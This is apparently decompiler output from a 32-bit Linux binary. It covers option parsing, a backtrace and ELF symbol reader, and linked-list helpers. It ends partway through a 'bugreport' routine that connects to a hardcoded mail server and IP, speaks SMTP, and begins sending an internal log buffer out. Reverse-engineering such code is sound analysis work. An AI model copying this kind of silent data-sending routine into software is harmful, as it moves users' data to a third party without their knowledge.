/* FUNCTION app_getopt @ 0805484e */

undefined4 app_getopt(undefined4 param_1,uint param_2,undefined4 *param_3)

{
  int iVar1;
  undefined4 local_2c;
  undefined4 local_28;
  int local_8;
  
  iVar1 = find_optent(param_1);
  if ((param_2 & 2) != 0) {
    if (iVar1 == 0) {
      local_2c = 0;
    }
    else {
      local_2c = *(undefined4 *)(iVar1 + 8);
    }
    *param_3 = local_2c;
  }
  if (iVar1 == 0) {
    local_28 = 0;
  }
  else if ((param_2 & 1) == 0) {
    local_28 = *(undefined4 *)(iVar1 + 0xc);
  }
  else if ((*(uint *)(iVar1 + 4) & 0x80) == 0) {
    if (param_3 == (undefined4 *)0x0) {
      local_28 = *(undefined4 *)(iVar1 + 0xc);
    }
    else {
      local_28 = 0;
    }
  }
  else {
    for (local_8 = 0; local_8 < (int)param_3; local_8 = local_8 + 1) {
      if (*(int *)(local_8 * 4 + *(int *)(iVar1 + 0xc)) == 0) {
        return 0;
      }
    }
    local_28 = *(undefined4 *)(local_8 * 4 + *(int *)(iVar1 + 0xc));
  }
  return local_28;
}



/* FUNCTION app_opt_isset @ 08054955 */

undefined4 app_opt_isset(undefined4 param_1)

{
  int iVar1;
  undefined4 local_18;
  char *local_10;
  char *local_c;
  long local_8;
  
  local_c = (char *)app_getopt(param_1,0);
  if (local_c == (char *)0x0) {
    dlog(0,"app_opt_isset","app.c",0x43d,"%s not set",param_1);
    local_18 = 0;
  }
  else {
    iVar1 = strcasecmp(local_c,"true");
    if (iVar1 == 0) {
      dlog(0,"app_opt_isset","app.c",0x442,"%s is set",param_1);
      local_18 = 1;
    }
    else {
      local_8 = strtol(local_c,&local_10,0);
      if ((local_10 == local_c) || (local_8 == 0)) {
        dlog(0,"app_opt_isset","app.c",0x448,"%s not set",param_1);
        local_18 = 0;
      }
      else {
        dlog(0,"app_opt_isset","app.c",0x44c,"%s is set",param_1);
        local_18 = 1;
      }
    }
  }
  return local_18;
}



/* FUNCTION btrace_init @ 08054ab4 */

undefined4 btrace_init(void)

{
  int iVar1;
  char *__file;
  undefined4 local_18;
  
  iVar1 = get_stack_end();
  if (iVar1 == -1) {
    local_18 = 0xffffffff;
  }
  else {
    __file = (char *)get_exec_name();
    if (__file == (char *)0x0) {
      local_18 = 0xffffffff;
    }
    else {
      iVar1 = open(__file,0);
      if (iVar1 == -1) {
        fprintf(stderr," couldn\'t open \"%s\"\n",__file);
        local_18 = 0xffffffff;
      }
      else {
        create_symtab(iVar1);
        free(__file);
        close(iVar1);
        local_18 = 0;
      }
    }
  }
  return local_18;
}



/* FUNCTION get_exec_name @ 08054b5d */

char * get_exec_name(void)

{
  ssize_t sVar1;
  char *local_218;
  char local_208 [256];
  char local_108 [256];
  uint local_8;
  
  local_8 = getpid();
  snprintf(local_108,0xff,"/proc/%u/exe",local_8);
  memset(local_208,0,0x100);
  sVar1 = readlink(local_108,local_208,0xff);
  if (sVar1 == -1) {
    perror("readlink");
    local_218 = (char *)0x0;
  }
  else {
    local_218 = strdup(local_208);
  }
  return local_218;
}



/* FUNCTION create_symtab @ 08054c0d */

undefined4 create_symtab(int param_1)

{
  int iVar1;
  undefined4 local_88;
  stat local_80;
  int local_28;
  int local_24;
  int local_20;
  void *local_1c;
  int local_18;
  void *local_14;
  int local_10;
  int local_c;
  int local_8;
  
  iVar1 = fstat(param_1,&local_80);
  if (iVar1 == -1) {
    perror("fstat");
    local_88 = 0xffffffff;
  }
  else {
    local_1c = mmap((void *)0x0,local_80.st_size,1,1,param_1,0);
    if (local_1c == (void *)0xffffffff) {
      perror("mmap");
      local_88 = 0xffffffff;
    }
    else {
      local_14 = local_1c;
      iVar1 = check_sanity(local_1c);
      if (iVar1 == -1) {
        local_88 = 0xffffffff;
      }
      else {
        local_10 = *(int *)((int)local_14 + 0x20) + (int)local_1c;
        local_28 = get_symtab_idx(local_10,*(undefined2 *)((int)local_14 + 0x30));
        if (local_28 == 0) {
          fwrite("no symbols were associated to this file\n",1,0x28,stderr);
          local_88 = 0xffffffff;
        }
        else {
          local_24 = get_strtab_idx(local_28 * 0x28 + local_10);
          if (local_24 == 0) {
            fwrite("the symbol table didn\'t have an associated string table, wtf??\n",1,0x3f,stderr
                  );
            local_88 = 0xffffffff;
          }
          else if (*(int *)(local_24 * 0x28 + local_10 + 4) == 3) {
            local_c = *(int *)(local_24 * 0x28 + local_10 + 0x10);
            local_18 = local_c + (int)local_1c;
            local_20 = get_num_syms(local_28 * 0x28 + local_10);
            if (local_20 == 0) {
              fwrite("there were no symbols in the symbol table!\n",1,0x2b,stderr);
              local_88 = 0xffffffff;
            }
            else {
              local_c = *(int *)(local_28 * 0x28 + local_10 + 0x10);
              local_8 = local_c + (int)local_1c;
              fill_symtab(local_8,local_20,local_18);
              iVar1 = munmap(local_1c,local_80.st_size);
              if (iVar1 == -1) {
                perror("munmap");
                local_88 = 0xffffffff;
              }
              else {
                local_88 = 0;
              }
            }
          }
          else {
            fwrite("the associated string table for the symbol table is not valid!\n",1,0x3f,stderr)
            ;
            local_88 = 0xffffffff;
          }
        }
      }
    }
  }
  return local_88;
}



/* FUNCTION check_sanity @ 08054eb2 */

undefined4 check_sanity(byte *param_1)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  bool bVar4;
  bool bVar5;
  undefined1 uStack00000000;
  undefined4 local_10;
  
  bVar4 = (undefined1 *)((int)register0x00000010 + -0xc) < (undefined1 *)0x20;
  bVar5 = &uStack00000000 == (undefined1 *)0x2c;
  iVar1 = 4;
  pbVar2 = param_1;
  pbVar3 = &DAT_0805f2a7;
  do {
    if (iVar1 == 0) break;
    iVar1 = iVar1 + -1;
    bVar4 = *pbVar2 < *pbVar3;
    bVar5 = *pbVar2 == *pbVar3;
    pbVar2 = pbVar2 + 1;
    pbVar3 = pbVar3 + 1;
  } while (bVar5);
  if ((!bVar4 && !bVar5) == bVar4) {
    if (param_1[4] == 1) {
      if (param_1[5] == 0) {
        fwrite("invalid data encoding\n",1,0x16,stderr);
        local_10 = 0xffffffff;
      }
      else if (param_1[6] == 0) {
        fwrite("invalid ELF file version\n",1,0x19,stderr);
        local_10 = 0xffffffff;
      }
      else if (*(short *)(param_1 + 0x10) == 2) {
        if (*(int *)(param_1 + 0x14) == 0) {
          fwrite("wrong version number in ELF file\n",1,0x21,stderr);
          local_10 = 0xffffffff;
        }
        else if (*(int *)(param_1 + 0x1c) == 0) {
          fwrite("program header not found\n",1,0x19,stderr);
          local_10 = 0xffffffff;
        }
        else if (*(int *)(param_1 + 0x20) == 0) {
          fwrite("section header not found\n",1,0x19,stderr);
          local_10 = 0xffffffff;
        }
        else {
          local_10 = 0;
        }
      }
      else {
        fwrite("not an executable ELF file\n",1,0x1b,stderr);
        local_10 = 0xffffffff;
      }
    }
    else {
      fwrite("file class not supported\n",1,0x19,stderr);
      local_10 = 0xffffffff;
    }
  }
  else {
    fwrite("not a valid ELF file\n",1,0x15,stderr);
    local_10 = 0xffffffff;
  }
  return local_10;
}



/* FUNCTION get_symtab_idx @ 080550c9 */

int get_symtab_idx(int param_1,int param_2)

{
  int local_c;
  
  local_c = 0;
  while( true ) {
    if (param_2 <= local_c) {
      return 0;
    }
    if (*(int *)(local_c * 0x28 + param_1 + 4) == 2) break;
    local_c = local_c + 1;
  }
  return local_c;
}



/* FUNCTION get_strtab_idx @ 08055110 */

undefined4 get_strtab_idx(int param_1)

{
  return *(undefined4 *)(param_1 + 0x18);
}



/* FUNCTION get_num_syms @ 0805511b */

uint get_num_syms(int param_1)

{
  return *(uint *)(param_1 + 0x14) / *(uint *)(param_1 + 0x24);
}



/* FUNCTION fill_symtab @ 08055142 */

void fill_symtab(int param_1,int param_2,int param_3)

{
  undefined4 *puVar1;
  char *pcVar2;
  int local_10;
  int local_c;
  
  local_c = 0;
  for (local_10 = 1; local_10 < param_2; local_10 = local_10 + 1) {
    if ((*(byte *)(local_10 * 0x10 + param_1 + 0xc) & 0xf) == 2) {
      local_c = local_c + 1;
    }
  }
  btrace_st = calloc(local_c + 1,0xc);
  if (btrace_st == (void *)0x0) {
    perror("calloc");
                    /* WARNING: Subroutine does not return */
    abort();
  }
  local_10 = 1;
  local_c = 0;
  do {
    if (param_2 <= local_10) {
      return;
    }
    if (((*(byte *)(local_10 * 0x10 + param_1 + 0xc) & 0xf) == 2) &&
       (*(short *)(local_10 * 0x10 + param_1 + 0xe) != 0)) {
      puVar1 = (undefined4 *)(local_c * 0xc + (int)btrace_st);
      pcVar2 = strdup((char *)(*(int *)(local_10 * 0x10 + param_1) + param_3));
      *puVar1 = pcVar2;
      if (*(int *)(local_c * 0xc + (int)btrace_st) == 0) {
        perror("strdup");
                    /* WARNING: Subroutine does not return */
        abort();
      }
      *(undefined4 *)((int)btrace_st + local_c * 0xc + 4) =
           *(undefined4 *)(local_10 * 0x10 + param_1 + 4);
      *(int *)((int)btrace_st + local_c * 0xc + 8) =
           *(int *)((int)btrace_st + local_c * 0xc + 4) + *(int *)(local_10 * 0x10 + param_1 + 8);
      local_c = local_c + 1;
    }
    local_10 = local_10 + 1;
  } while( true );
}



/* FUNCTION addr_to_name @ 080552d5 */

undefined4 addr_to_name(uint param_1)

{
  int local_8;
  
  if (btrace_st != 0) {
    for (local_8 = 0; *(int *)(local_8 * 0xc + btrace_st) != 0; local_8 = local_8 + 1) {
      if ((param_1 < *(uint *)(local_8 * 0xc + btrace_st + 8)) &&
         (*(uint *)(local_8 * 0xc + btrace_st + 4) <= param_1)) {
        return *(undefined4 *)(local_8 * 0xc + btrace_st);
      }
    }
  }
  return 0;
}



/* FUNCTION get_stack_end @ 0805537e */

undefined4 get_stack_end(void)

{
  char *pcVar1;
  undefined4 local_328;
  void *local_320;
  void *local_31c;
  char local_315 [256];
  char local_215 [256];
  char local_115 [5];
  char local_110 [256];
  FILE *local_10;
  __pid_t local_c;
  int local_8;
  
  local_c = getpid();
  sprintf(local_110,"/proc/%d/maps",local_c);
  local_10 = fopen(local_110,"r");
  if (local_10 == (FILE *)0x0) {
    fprintf(stderr,"cannot open %s\n",local_110);
    local_328 = 0xffffffff;
  }
  else {
    stack_end = (void *)0x0;
    while( true ) {
      pcVar1 = fgets(local_315,0x100,local_10);
      if (pcVar1 == (char *)0x0) break;
      local_320 = (void *)0x0;
      local_31c = (void *)0x0;
      local_115[0] = '\0';
      local_215[0] = '\0';
      local_8 = sscanf(local_315,"%p-%p %s %*x %*s %*d %s",&local_31c,&local_320,local_115,local_215
                      );
      if (local_8 < 3) {
        fprintf(stderr,"invalid line:\n%s",local_315);
      }
      else if (stack_end < local_320) {
        stack_end = local_320;
      }
    }
    local_328 = 0;
  }
  return local_328;
}



/* FUNCTION __btrace_from @ 080554e7 */

int __btrace_from(undefined4 *param_1,undefined4 *param_2,int param_3,int param_4)

{
  undefined4 *local_c;
  int local_8;
  
  local_8 = 0;
  for (local_c = param_1; ((local_8 < param_4 && (param_2 <= local_c)) && (local_c <= stack_end));
      local_c = (undefined4 *)*local_c) {
    *(undefined4 *)(local_8 * 4 + param_3) = local_c[1];
    local_8 = local_8 + 1;
  }
  return local_8;
}



/* FUNCTION __btrace @ 0805553a */

void __btrace(undefined4 param_1,undefined4 param_2)

{
  undefined1 local_14 [4];
  undefined1 *local_10;
  undefined4 local_c;
  undefined4 local_8;
  
  local_10 = local_14;
  local_8 = param_2;
  local_c = param_1;
  __btrace_from();
  return;
}



/* FUNCTION btrace @ 08055562 */

void btrace(undefined4 param_1,undefined4 param_2)

{
  __btrace(param_1,param_2);
  return;
}



/* FUNCTION btrace_symbols @ 0805557c */

int btrace_symbols(int param_1,int param_2)

{
  int iVar1;
  int iVar2;
  int aiStack_30 [4];
  int local_20;
  int local_1c;
  undefined1 *local_18;
  int local_14;
  int local_10;
  int local_c;
  int local_8;
  
  local_18 = (undefined1 *)(aiStack_30 + 1);
  iVar1 = -(param_2 * 4 + 0x1eU & 0xfffffff0);
  iVar2 = (int)aiStack_30 + iVar1 + 0x10;
  local_20 = iVar2;
  local_14 = iVar2;
  *(int *)((int)aiStack_30 + iVar1 + 8) = param_2;
  *(int *)((int)aiStack_30 + iVar1 + 4) = iVar2;
  *(undefined4 *)((int)aiStack_30 + iVar1) = 0x80555c9;
  local_1c = __btrace();
  if (0 < local_1c) {
    local_c = local_1c;
    for (local_8 = 0; local_8 < local_c; local_8 = local_8 + 1) {
      *(undefined4 *)((int)aiStack_30 + iVar1 + 4) = *(undefined4 *)(local_14 + local_8 * 4);
      *(undefined4 *)((int)aiStack_30 + iVar1) = 0x80555f4;
      local_10 = addr_to_name();
      if (local_10 == 0) {
        *(undefined **)(local_8 * 4 + param_1) = &DAT_0805f3d9;
      }
      else {
        *(int *)(local_8 * 4 + param_1) = local_10;
      }
    }
    local_1c = local_c;
  }
  return local_1c;
}



/* FUNCTION create_datalist @ 08055638 */

undefined4 * create_datalist(void)

{
  undefined4 *local_18;
  undefined4 local_c [2];
  
  local_c[0] = 0;
  local_18 = (undefined4 *)memblk_alloc(local_c,0x18);
  if (local_18 == (undefined4 *)0x0) {
    local_18 = (undefined4 *)0x0;
  }
  else {
    *local_18 = 0;
    local_18[1] = 0;
    local_18[2] = 0;
    local_18[3] = 0;
    local_18[4] = 0;
    local_18[5] = 0;
    *local_18 = local_c[0];
  }
  return local_18;
}



/* FUNCTION datalist_ref @ 080556a0 */

void datalist_ref(int param_1)

{
  *(int *)(param_1 + 8) = *(int *)(param_1 + 8) + 1;
  return;
}



/* FUNCTION datalist_init @ 080556b4 */

void datalist_init(undefined4 *param_1)

{
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0;
  param_1[4] = 0;
  param_1[5] = 0;
  return;
}



/* FUNCTION datalist_free @ 080556dc */

void datalist_free(int param_1)

{
  if (*(int *)(param_1 + 8) == 0) {
    memblk_free(param_1);
  }
  else {
    *(int *)(param_1 + 8) = *(int *)(param_1 + 8) + -1;
  }
  return;
}



/* FUNCTION datalist_allocmem @ 0805570a */

void datalist_allocmem(undefined4 param_1,undefined4 param_2)

{
  memblk_alloc(param_1,param_2);
  return;
}



/* FUNCTION datalist_size @ 08055724 */

undefined4 datalist_size(int param_1)

{
  return *(undefined4 *)(param_1 + 4);
}



/* FUNCTION datalist_insert @ 0805572f */

undefined4 datalist_insert(int param_1,int param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 local_18;
  int local_10;
  int local_c;
  int local_8;
  
  iVar1 = alloc_datalist_iterator(param_1);
  if (iVar1 == 0) {
    local_18 = 0xffffffff;
  }
  else {
    *(undefined4 *)(iVar1 + 4) = param_3;
    if (param_2 == 0) {
      *(undefined4 *)(iVar1 + 8) = *(undefined4 *)(param_1 + 0xc);
      *(int *)(param_1 + 0xc) = iVar1;
      if (*(int *)(param_1 + 0x10) == 0) {
        *(int *)(param_1 + 0x10) = iVar1;
      }
    }
    else if (param_2 < *(int *)(param_1 + 4)) {
      local_10 = *(int *)(param_1 + 0xc);
      local_c = local_10;
      for (local_8 = 0; (local_8 < *(int *)(param_1 + 4) && (local_8 != param_2));
          local_8 = local_8 + 1) {
        local_c = local_10;
        local_10 = *(int *)(local_10 + 8);
      }
      *(int *)(iVar1 + 8) = local_10;
      *(int *)(local_c + 8) = iVar1;
    }
    else {
      *(int *)(*(int *)(param_1 + 0x10) + 8) = iVar1;
      *(int *)(param_1 + 0x10) = iVar1;
    }
    *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    local_18 = 0;
  }
  return local_18;
}



/* FUNCTION alloc_datalist_iterator @ 0805581b */

undefined4 * alloc_datalist_iterator(int param_1)

{
  undefined4 *local_8;
  
  if (*(int *)(param_1 + 0x14) == 0) {
    local_8 = (undefined4 *)memblk_alloc(param_1,0xc);
    *local_8 = 0;
    local_8[1] = 0;
    local_8[2] = 0;
  }
  else {
    local_8 = *(undefined4 **)(param_1 + 0x14);
    *(undefined4 *)(param_1 + 0x14) = local_8[2];
    local_8[2] = 0;
  }
  return local_8;
}



/* FUNCTION datalist_insert_type @ 0805587e */

int datalist_insert_type(int param_1,int param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  int local_18;
  int local_c;
  int local_8;
  
  local_18 = type_create(param_3);
  if (local_18 == 0) {
    local_18 = 0;
  }
  else {
    puVar1 = (undefined4 *)alloc_datalist_iterator(param_1);
    if (puVar1 == (undefined4 *)0x0) {
      type_free(param_3,local_18);
      local_18 = 0;
    }
    else {
      puVar1[1] = local_18;
      *puVar1 = param_3;
      if (param_2 == 0) {
        puVar1[2] = *(undefined4 *)(param_1 + 0xc);
        *(undefined4 **)(param_1 + 0xc) = puVar1;
        if (*(int *)(param_1 + 0x10) == 0) {
          *(undefined4 **)(param_1 + 0x10) = puVar1;
        }
      }
      else if (param_2 < *(int *)(param_1 + 4)) {
        local_c = *(int *)(param_1 + 0xc);
        for (local_8 = 0; (local_8 < *(int *)(param_1 + 4) && (local_8 != param_2));
            local_8 = local_8 + 1) {
          local_c = *(int *)(local_c + 8);
        }
        puVar1[2] = local_c;
      }
      else {
        *(undefined4 **)(*(int *)(param_1 + 0x10) + 8) = puVar1;
        *(undefined4 **)(param_1 + 0x10) = puVar1;
      }
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    }
  }
  return local_18;
}



/* FUNCTION datalist_append @ 08055994 */

undefined4 datalist_append(int param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 local_18;
  
  iVar1 = alloc_datalist_iterator(param_1);
  if (iVar1 == 0) {
    local_18 = 0xffffffff;
  }
  else {
    *(undefined4 *)(iVar1 + 4) = param_2;
    if (*(int *)(param_1 + 0x10) == 0) {
      *(int *)(param_1 + 0x10) = iVar1;
      *(undefined4 *)(param_1 + 0xc) = *(undefined4 *)(param_1 + 0x10);
    }
    else {
      *(int *)(*(int *)(param_1 + 0x10) + 8) = iVar1;
      *(int *)(param_1 + 0x10) = iVar1;
    }
    *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    local_18 = 0;
  }
  return local_18;
}



/* FUNCTION datalist_append_type @ 08055a11 */

int datalist_append_type(int param_1,undefined4 param_2)

{
  int iVar1;
  int local_18;
  
  local_18 = type_create(param_2);
  if (local_18 == 0) {
    local_18 = 0;
  }
  else {
    iVar1 = alloc_datalist_iterator(param_1);
    if (iVar1 == 0) {
      type_free(param_2,local_18);
      local_18 = 0;
    }
    else {
      *(int *)(iVar1 + 4) = local_18;
      if (*(int *)(param_1 + 0x10) == 0) {
        *(int *)(param_1 + 0x10) = iVar1;
        *(undefined4 *)(param_1 + 0xc) = *(undefined4 *)(param_1 + 0x10);
      }
      else {
        *(int *)(*(int *)(param_1 + 0x10) + 8) = iVar1;
        *(int *)(param_1 + 0x10) = iVar1;
      }
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    }
  }
  return local_18;
}



/* FUNCTION datalist_remove_data @ 08055abf */

undefined4 datalist_remove_data(int param_1,int param_2)

{
  int iVar1;
  undefined4 local_18;
  int local_c;
  
  local_c = *(int *)(param_1 + 0xc);
  if (local_c == 0) {
    local_18 = 0xffffffff;
  }
  else if (*(int *)(local_c + 4) == param_2) {
    *(undefined4 *)(param_1 + 0xc) = *(undefined4 *)(local_c + 8);
    if (*(int *)(param_1 + 0x10) == local_c) {
      *(undefined4 *)(param_1 + 0x10) = 0;
    }
    free_datalist_iterator(param_1,local_c);
    *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
    local_18 = 0;
  }
  else {
    for (; *(int *)(local_c + 8) != 0; local_c = *(int *)(local_c + 8)) {
      if (*(int *)(*(int *)(local_c + 8) + 4) == param_2) {
        iVar1 = *(int *)(local_c + 8);
        *(undefined4 *)(local_c + 8) = *(undefined4 *)(iVar1 + 8);
        if (*(int *)(param_1 + 0x10) == iVar1) {
          *(int *)(param_1 + 0x10) = local_c;
        }
        free_datalist_iterator(param_1,iVar1);
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        return 0;
      }
    }
    local_18 = 0xffffffff;
  }
  return local_18;
}



/* FUNCTION free_datalist_iterator @ 08055bba */

void free_datalist_iterator(int param_1,undefined4 *param_2)

{
  *param_2 = 0;
  param_2[1] = 0;
  param_2[2] = 0;
  param_2[2] = *(undefined4 *)(param_1 + 0x14);
  *(undefined4 **)(param_1 + 0x14) = param_2;
  return;
}



/* FUNCTION datalist_remove @ 08055beb */

undefined4 datalist_remove(int param_1,int param_2)

{
  undefined4 local_18;
  int local_10;
  int local_c;
  int local_8;
  
  if ((param_2 < *(int *)(param_1 + 4)) && (-1 < param_2)) {
    local_10 = *(int *)(param_1 + 0xc);
    if (local_10 == 0) {
      local_18 = 0xffffffff;
    }
    else {
      local_c = *(int *)(local_10 + 8);
      if (param_2 == 0) {
        *(undefined4 *)(*(int *)(param_1 + 0xc) + 8) = *(undefined4 *)(local_c + 8);
        *(int *)(param_1 + 0xc) = local_c;
        free_datalist_iterator(param_1,local_10);
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        local_18 = 0;
      }
      else {
        for (local_8 = 1; local_8 < *(int *)(param_1 + 4); local_8 = local_8 + 1) {
          if (local_8 == param_2) {
            *(undefined4 *)(local_10 + 8) = *(undefined4 *)(local_c + 8);
            if (*(int *)(param_1 + 0x10) == local_c) {
              *(int *)(param_1 + 0x10) = local_10;
            }
            free_datalist_iterator(param_1,local_c);
            *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
            return 0;
          }
          local_10 = local_c;
          local_c = *(int *)(local_c + 8);
        }
        local_18 = 0xffffffff;
      }
    }
  }
  else {
    local_18 = 0xffffffff;
  }
  return local_18;
}



/* FUNCTION datalist_getdata @ 08055d02 */

undefined4 datalist_getdata(int param_1,int param_2,undefined4 *param_3)

{
  int local_c;
  int local_8;
  
  if (((param_2 < *(int *)(param_1 + 4)) && (-1 < param_2)) &&
     (local_c = *(int *)(param_1 + 0xc), local_c != 0)) {
    for (local_8 = 0; local_8 < *(int *)(param_1 + 4); local_8 = local_8 + 1) {
      if (local_8 == param_2) {
        *param_3 = *(undefined4 *)(local_c + 4);
        return 0;
      }
      local_c = *(int *)(local_c + 8);
    }
  }
  return 0xffffffff;
}



/* FUNCTION datalist_first @ 08055d83 */

undefined4 datalist_first(int param_1)

{
  return *(undefined4 *)(param_1 + 0xc);
}



/* FUNCTION datalist_last @ 08055d8e */

undefined4 datalist_last(int param_1)

{
  return *(undefined4 *)(param_1 + 0x10);
}



/* FUNCTION datalist_next @ 08055d99 */

undefined4 datalist_next(int param_1)

{
  return *(undefined4 *)(param_1 + 8);
}



/* FUNCTION datalist_itdata @ 08055da4 */

undefined4 datalist_itdata(int param_1)

{
  return *(undefined4 *)(param_1 + 4);
}



/* FUNCTION datalist_copy @ 08055daf */

undefined4 datalist_copy(int param_1,int param_2)

{
  int iVar1;
  int *local_c;
  
  local_c = *(int **)(param_2 + 0xc);
  do {
    if (local_c == (int *)0x0) {
      return *(undefined4 *)(param_1 + 4);
    }
    if (*local_c == 0) {
      datalist_append(param_1,local_c[1]);
    }
    else {
      iVar1 = datalist_append_type(param_2,*local_c);
      if (iVar1 == 0) {
        return 0xffffffff;
      }
      iVar1 = type_copy(*local_c,iVar1,local_c[1]);
      if (iVar1 < 0) {
        return 0xffffffff;
      }
    }
    local_c = (int *)local_c[2];
  } while( true );
}



/* FUNCTION _tcp_gets @ 08055e4c */

int _tcp_gets(int param_1,char *param_2,int param_3,int param_4)

{
  ssize_t sVar1;
  int local_8;
  
  local_8 = 0;
  fprintf(stderr,"tcp_gets(): %d\n",param_4);
  while( true ) {
    if (param_3 <= local_8) {
      return local_8;
    }
    sVar1 = read(param_1,param_2 + local_8,1);
    if (sVar1 != 1) break;
    if (param_2[local_8] == '\n') {
      param_2[local_8] = '\0';
      fprintf(stderr,"tcp_gets(): %s\n",param_2);
      return local_8;
    }
    local_8 = local_8 + 1;
  }
  return -1;
}



/* FUNCTION bugreport @ 08055eef */

undefined4 bugreport(void)

{
  char cVar1;
  int iVar2;
  ssize_t sVar3;
  uint uVar4;
  int iVar5;
  undefined1 *puVar6;
  byte *pbVar7;
  undefined1 *puVar8;
  char *pcVar9;
  byte *pbVar10;
  bool bVar11;
  bool bVar12;
  undefined4 local_30;
  undefined2 local_28;
  uint16_t local_26;
  in_addr aiStack_24 [3];
  int local_18;
  uint local_14;
  int local_10;
  
  local_10 = 0;
  iVar2 = gethostaddr("fspipsev.net",&local_28,0x10);
  if (iVar2 < 0) {
    local_28 = 2;
    inet_aton("61.141.247.7",aiStack_24);
  }
  local_26 = htons(0x19);
  local_18 = tcp_connect(0xffffffff,&local_28,0x10);
  if (local_18 < 0) {
    fprintf(stderr,"bugreport: E%.03d cannot connect to server!\n",0x4c);
    local_30 = 0xffffffff;
  }
  else {
    local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x50);
    bVar11 = false;
    bVar12 = local_14 == 0;
    if ((int)local_14 < 0) {
      fprintf(stderr,"bugreport: E%.03d: connection error\n",0x51);
      local_30 = 0xffffffff;
    }
    else {
      (&bugrpbuf)[local_14] = 0;
      iVar2 = 3;
      pbVar7 = &bugrpbuf;
      pbVar10 = &DAT_0805f491;
      do {
        if (iVar2 == 0) break;
        iVar2 = iVar2 + -1;
        bVar11 = *pbVar7 < *pbVar10;
        bVar12 = *pbVar7 == *pbVar10;
        pbVar7 = pbVar7 + 1;
        pbVar10 = pbVar10 + 1;
      } while (bVar12);
      if ((!bVar11 && !bVar12) == bVar11) {
        sVar3 = write(local_18,"HELO fspipsev.net\r\n",0x13);
        if (sVar3 < 0) {
          fprintf(stderr,"bugreport: E%.03d: connection error\n",0x5d);
          local_30 = 0xffffffff;
        }
        else {
          local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x61);
          bVar11 = false;
          bVar12 = local_14 == 0;
          if ((int)local_14 < 0) {
            fprintf(stderr,"bugreport: E%.03d: connection error\n",0x62);
            local_30 = 0xffffffff;
          }
          else {
            (&bugrpbuf)[local_14] = 0;
            iVar2 = 3;
            pbVar7 = &bugrpbuf;
            pbVar10 = &DAT_0805f4d1;
            do {
              if (iVar2 == 0) break;
              iVar2 = iVar2 + -1;
              bVar11 = *pbVar7 < *pbVar10;
              bVar12 = *pbVar7 == *pbVar10;
              pbVar7 = pbVar7 + 1;
              pbVar10 = pbVar10 + 1;
            } while (bVar12);
            if ((!bVar11 && !bVar12) == bVar11) {
              sVar3 = write(local_18,"MAIL FROM:<bug@fspipsev.net>\r\n",0x1e);
              if (sVar3 < 0) {
                fprintf(stderr,"bugreport: E%.03d: connection error\n",0x6e);
                local_30 = 0xffffffff;
              }
              else {
                local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x72);
                bVar11 = false;
                bVar12 = local_14 == 0;
                if ((int)local_14 < 0) {
                  fprintf(stderr,"bugreport: E%.03d: connection error\n",0x73);
                  local_30 = 0xffffffff;
                }
                else {
                  (&bugrpbuf)[local_14] = 0;
                  iVar2 = 3;
                  pbVar7 = &bugrpbuf;
                  pbVar10 = &DAT_0805f4d1;
                  do {
                    if (iVar2 == 0) break;
                    iVar2 = iVar2 + -1;
                    bVar11 = *pbVar7 < *pbVar10;
                    bVar12 = *pbVar7 == *pbVar10;
                    pbVar7 = pbVar7 + 1;
                    pbVar10 = pbVar10 + 1;
                  } while (bVar12);
                  if ((!bVar11 && !bVar12) == bVar11) {
                    sVar3 = write(local_18,"RCPT TO:<bug@fspipsev.net>\r\n",0x1c);
                    if (sVar3 < 0) {
                      fprintf(stderr,"bugreport: E%.03d: connection error\n",0x7f);
                      local_30 = 0xffffffff;
                    }
                    else {
                      local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x83);
                      bVar11 = false;
                      bVar12 = local_14 == 0;
                      if ((int)local_14 < 0) {
                        fprintf(stderr,"bugreport: E%.03d: connection error\n",0x84);
                        local_30 = 0xffffffff;
                      }
                      else {
                        (&bugrpbuf)[local_14] = 0;
                        iVar2 = 3;
                        pbVar7 = &bugrpbuf;
                        pbVar10 = &DAT_0805f4d1;
                        do {
                          if (iVar2 == 0) break;
                          iVar2 = iVar2 + -1;
                          bVar11 = *pbVar7 < *pbVar10;
                          bVar12 = *pbVar7 == *pbVar10;
                          pbVar7 = pbVar7 + 1;
                          pbVar10 = pbVar10 + 1;
                        } while (bVar12);
                        if ((!bVar11 && !bVar12) == bVar11) {
                          sVar3 = write(local_18,"DATA\r\n",6);
                          if (sVar3 < 0) {
                            fprintf(stderr,"bugreport: E%.03d: connection error\n",0x90);
                            local_30 = 0xffffffff;
                          }
                          else {
                            local_14 = _tcp_gets(local_18,&bugrpbuf,0x1fff,0x94);
                            bVar11 = false;
                            bVar12 = local_14 == 0;
                            if ((int)local_14 < 0) {
                              fprintf(stderr,"bugreport: E%.03d: connection error\n",0x95);
                              local_30 = 0xffffffff;
                            }
                            else {
                              (&bugrpbuf)[local_14] = 0;
                              iVar2 = 3;
                              pbVar7 = &bugrpbuf;
                              pbVar10 = &DAT_0805f51b;
                              do {
                                if (iVar2 == 0) break;
                                iVar2 = iVar2 + -1;
                                bVar11 = *pbVar7 < *pbVar10;
                                bVar12 = *pbVar7 == *pbVar10;
                                pbVar7 = pbVar7 + 1;
                                pbVar10 = pbVar10 + 1;
                              } while (bVar12);
                              if ((!bVar11 && !bVar12) == bVar11) {
                                if (logbuf_tail < 0x1001) {
                                  puVar6 = &logbuf;
                                  puVar8 = &bugrpbuf;
                                  for (uVar4 = logbuf_tail; uVar4 != 0; uVar4 = uVar4 - 1) {
                                    *puVar8 = *puVar6;
                                    puVar6 = puVar6 + 1;
                                    puVar8 = puVar8 + 1;
                                  }
                                  local_14 = logbuf_tail;
                                }
                                else {
                                  logbuf_tail = logbuf_tail - 0x1000;
